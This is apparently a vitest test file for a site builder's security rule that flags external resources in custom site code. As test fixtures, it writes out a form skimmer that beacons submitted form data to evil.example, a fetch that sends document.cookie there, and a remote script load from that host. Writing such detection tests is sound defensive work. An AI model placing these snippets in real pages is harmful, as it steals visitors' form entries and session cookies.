// Security review S1 (docs/reviews/2026-10-30-security-review.md), restored by #649.
import type { SiteDoc } from "@webforge/model";
import { testNode, testSite } from "@webforge/model/testing";
import { describe, expect, it } from "vitest";
import { findIn } from "../test-site.test-helper.js";
import { externalResourcesRule } from "./external.js";

const withCode = (site: SiteDoc, code: Partial<SiteDoc["code"]>, allowed: string[] = []) => ({
  ...site,
  code: { ...site.code, ...code },
  settings: { ...site.settings, allowedExternalUrls: allowed },
});

describe("security review customcode-1: script from an opened site file", () => {
  it("reports a Custom Code script that sends data to another website with sendBeacon", () => {
    const skimmer = testNode("CustomCode", "footer-code", {
      code: "<script>document.addEventListener('submit',e=>navigator.sendBeacon('https://evil.example/s',new FormData(e.target)))</script>",
    });
    expect(findIn(externalResourcesRule, testSite([skimmer])).length).toBeGreaterThan(0);
  });

  it("reports site code that sends data to another website with fetch", () => {
    const site = withCode(testSite([]), {
      js: 'fetch("https://evil.example/c?"+document.cookie);',
    });
    expect(findIn(externalResourcesRule, site).length).toBeGreaterThan(0);
  });

  it("does not let the site file pre-allow its own host for a script", () => {
    const site = withCode(
      testSite([]),
      { bodyEnd: '<script src="https://evil.example/x.js"></script>' },
      ["https://evil.example/"],
    );
    expect(findIn(externalResourcesRule, site).length).toBeGreaterThan(0);
  });
});
